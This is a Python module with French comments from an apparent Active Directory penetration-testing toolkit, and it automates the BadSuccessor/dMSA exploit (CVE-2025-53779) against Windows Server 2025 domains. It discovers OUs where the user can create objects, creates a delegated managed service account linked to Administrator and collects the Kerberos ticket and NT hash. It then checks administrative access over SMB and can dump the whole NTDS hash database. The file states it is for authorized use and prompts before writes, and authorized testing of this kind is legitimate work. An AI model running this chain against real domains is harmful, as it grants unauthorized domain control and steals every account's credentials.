#!/usr/bin/env python3
"""
badsuccessor - Exploitation BadSuccessor / dMSA (Windows Server 2025).

CVE-2025-53779 (Akamai). Abuse la migration dMSA : un principal disposant de
CreateChild pour msDS-DelegatedManagedServiceAccount sur une OU peut créer un
dMSA, le lier à un compte privilégié (Administrator) via
msDS-ManagedAccountPrecededByLink + msDS-DelegatedMSAState=2, puis demander un
TGT dont le PAC porte les groupes de la cible -> Domain Admin.

Modèle d'exécution : DÉCOUVERTE exécutée (détection OS 2025 + OUs writable),
EXPLOITATION confirmée (création du dMSA = écriture AD réelle).

Voie d'exploitation : module NetExec mergé (-M badsuccessor), le plus simple.
Pré-requis terrain :
  - au moins un DC en Windows Server 2025
  - horloge synchro (faketime) car Kerberos
  - droits CreateChild sur une OU (révélés par la phase de découverte)

Le module génère un .ccache pour le dMSA. On propose ensuite la validation
(--use-kcache) et le dump NTDS (--ntds), confirmés.

USAGE LÉGITIME UNIQUEMENT : cible autorisée (mission, lab, CTF).

Exemples :
  # Découverte seule (qui peut faire BadSuccessor ?)
  adkit.py playbook badsuccessor 10.10.10.5 -d corp.local -u jdoe -p 'pass'

  # Exploitation : crée le dMSA lié à Administrator (confirmé)
  adkit.py playbook badsuccessor 10.10.10.5 -d corp.local -u jdoe -p 'pass' \
           --target-ou 'OU=Staff,DC=corp,DC=local' --dmsa-name adk \
           --target-account Administrator
"""

import argparse
import re
from datetime import datetime
from pathlib import Path

from ..core import Runner
from ..auth import _faketime_prefix, _creds_to_nxc


# ---------------------------------------------------------------------------
# Découverte : -M badsuccessor (détecte OS 2025 + OUs où on a CreateChild)
# ---------------------------------------------------------------------------

def discover(runner, target, creds, domain):
    """
    Lance le module de détection. Retourne le résultat + la liste des OUs
    exploitables parsées depuis la sortie.
    Sortie type :
      [+] Found domain controller ... Windows Server 2025: ...
      IT (S-1-5-...), OU=Staff,DC=corp,DC=htb
    """
    cmd = ["netexec", "ldap", target] + _creds_to_nxc(creds)
    cmd += ["-M", "badsuccessor"]
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd
    res = runner.run(cmd, name="bs_discover", timeout=300)

    text = res.get("stdout", "")
    res["server_2025"] = bool(re.search(r"Windows Server 2025", text))
    # Parse les lignes "<identité> (<SID>), OU=...,DC=...".
    # On isole l'identité réelle (dernier token avant la parenthèse) plutôt
    # que tout le préfixe NetExec (BADSUCCE... IP PORT HOST ...).
    ous = []
    for m in re.finditer(r"(\S+)\s*\((S-1-[0-9-]+)\),\s*(OU=\S+)", text):
        ous.append({"identity": m.group(1).strip(),
                    "sid": m.group(2), "ou": m.group(3).strip()})
    res["ous"] = ous
    if res["server_2025"]:
        runner._log("BADSUCCESSOR : DC Windows Server 2025 détecté.")
    else:
        runner._log("BADSUCCESSOR : pas de DC 2025 -> attaque impossible.")
    if ous:
        runner._log(f"BADSUCCESSOR : {len(ous)} OU(s) exploitable(s) trouvée(s).")
        for o in ous:
            runner._log(f"  - {o['identity']} a des droits sur {o['ou']}")
    return res


# ---------------------------------------------------------------------------
# Exploitation : -M badsuccessor avec options (création dMSA, confirmée)
# ---------------------------------------------------------------------------

def exploit(runner, target, creds, domain, target_ou, dmsa_name,
            target_account):
    """
    Crée le dMSA lié au compte cible via le module NetExec. Écriture AD réelle
    -> run_confirmed. Le module sauvegarde un <dmsa>$.ccache utilisable ensuite.
    """
    opts = (f"TARGET_OU={target_ou} DMSA_NAME={dmsa_name} "
            f"TARGET_ACCOUNT={target_account}")
    cmd = ["netexec", "ldap", target] + _creds_to_nxc(creds)
    cmd += ["-M", "badsuccessor", "-o"] + opts.split(" ")
    if creds.get("kerberos"):
        cmd = _faketime_prefix(target, runner) + cmd

    res = runner.run_confirmed(
        cmd, name="bs_exploit",
        action_desc=f"Créer le dMSA '{dmsa_name}$' dans '{target_ou}', lié à "
                    f"'{target_account}' (écriture AD : crée un compte et un "
                    f"lien de succession)",
        danger="high", timeout=400, cwd=runner.outdir)

    # Repérer le ccache produit (le module l'écrit dans le cwd).
    if res.get("status") == "ok":
        ccaches = sorted(runner.outdir.glob("*.ccache"),
                         key=lambda p: p.stat().st_mtime)
        if ccaches:
            res["ccache"] = str(ccaches[-1])
            runner._log(f"BADSUCCESSOR : ticket -> {ccaches[-1].name}")
        # Le module affiche aussi les clés (dont rc4 = NT hash). On les extrait.
        _extract_keys(runner, res.get("stdout", ""))
    return res


def _extract_keys(runner, text):
    """Extrait les clés (notamment le hash rc4/NT) affichées par le module."""
    keys = {}
    for m in re.finditer(r"(aes256|aes128|rc4)[\w_]*:\s*([0-9a-fA-F]{16,})",
                         text, re.I):
        keys[m.group(1).lower()] = m.group(2)
    if keys.get("rc4"):
        runner._log(f"BADSUCCESSOR : NT hash (rc4) du dMSA = {keys['rc4']}")
    return keys


# ---------------------------------------------------------------------------
# Post-exploitation : valider le ticket + dump NTDS (confirmés)
# ---------------------------------------------------------------------------

def validate_ticket(runner, target, ccache):
    """Valide le ccache du dMSA (--use-kcache) — recherche le (Pwn3d!)."""
    import os
    cmd = ["netexec", "smb", target, "--use-kcache"]
    env_note = f"KRB5CCNAME={Path(ccache).name}"
    r = runner.run_confirmed(
        cmd, name="bs_validate",
        action_desc=f"Valider le ticket dMSA ({env_note}) contre SMB",
        danger="low", timeout=200, cwd=runner.outdir)
    return r


def dump_ntds(runner, target, ccache):
    """Dump NTDS via le ticket dMSA (--use-kcache --ntds)."""
    cmd = ["netexec", "smb", target, "--use-kcache", "--ntds"]
    r = runner.run_confirmed(
        cmd, name="bs_ntds",
        action_desc="Dumper la base NTDS (tous les hashs du domaine) via le "
                    "ticket dMSA",
        danger="high", timeout=600, cwd=runner.outdir)
    return r


# ---------------------------------------------------------------------------
# Orchestration
# ---------------------------------------------------------------------------

def main(argv=None):
    p = argparse.ArgumentParser(description="Playbook BadSuccessor (dMSA).")
    p.add_argument("target", help="IP du DC")
    p.add_argument("-d", "--domain", default="")
    p.add_argument("-u", "--username", default="")
    p.add_argument("-p", "--password", default="")
    p.add_argument("-H", "--hash", default="")
    p.add_argument("-k", "--kerberos", action="store_true")
    p.add_argument("-o", "--outdir", default="")
    p.add_argument("--target-ou", default="",
                   help="OU où créer le dMSA (ex: 'OU=Staff,DC=corp,DC=htb')")
    p.add_argument("--dmsa-name", default="adk",
                   help="Nom du dMSA à créer (défaut: adk)")
    p.add_argument("--target-account", default="Administrator",
                   help="Compte privilégié à usurper (défaut: Administrator)")
    p.add_argument("--ntds", action="store_true",
                   help="Proposer le dump NTDS après exploitation")
    p.add_argument("--yes", action="store_true",
                   help="Auto-approuve toutes les actions (DANGER).")
    args = p.parse_args(argv)

    creds = {"username": args.username, "password": args.password,
             "hash": args.hash, "kerberos": args.kerberos}
    if not (args.username and args.domain):
        print("[-] BadSuccessor nécessite -u et -d.")
        return

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    outdir = (Path(args.outdir) if args.outdir
              else Path(f"badsuccessor_{args.target}_{ts}")).resolve()
    runner = Runner(outdir, assume_yes=args.yes)
    runner._log(f"=== Playbook BadSuccessor sur {args.target} ===")
    runner._log("Rappel : Kerberos -> synchronise l'horloge. Si UDP/123 fermé "
                "(pas de ntpdate), récupère l'heure du DC autrement "
                "(Get-Date via WinRM) et 'date -u -s'.")

    # 1) Découverte
    disc = discover(runner, args.target, creds, args.domain)
    if not disc.get("server_2025"):
        runner.report()
        print(f"\n[+] Résultats dans : {outdir}")
        return

    # 2) Exploitation (si la cible OU est fournie)
    if not args.target_ou:
        if disc.get("ous"):
            runner._log("BADSUCCESSOR : fournis --target-ou parmi les OUs "
                        "trouvées ci-dessus pour exploiter.")
        runner.report()
        print(f"\n[+] Résultats dans : {outdir}")
        return

    expl = exploit(runner, args.target, creds, args.domain, args.target_ou,
                   args.dmsa_name, args.target_account)

    # 3) Post-exploitation
    ccache = expl.get("ccache")
    if ccache:
        validate_ticket(runner, args.target, ccache)
        if args.ntds:
            dump_ntds(runner, args.target, ccache)
        runner._log("BADSUCCESSOR : nettoyage conseillé en fin de mission — "
                    "supprime le dMSA créé (CN=" + args.dmsa_name +
                    ",<OU>).")

    runner.report()
    runner._log("=== Playbook BadSuccessor terminé ===")
    print(f"\n[+] Résultats dans : {outdir}")
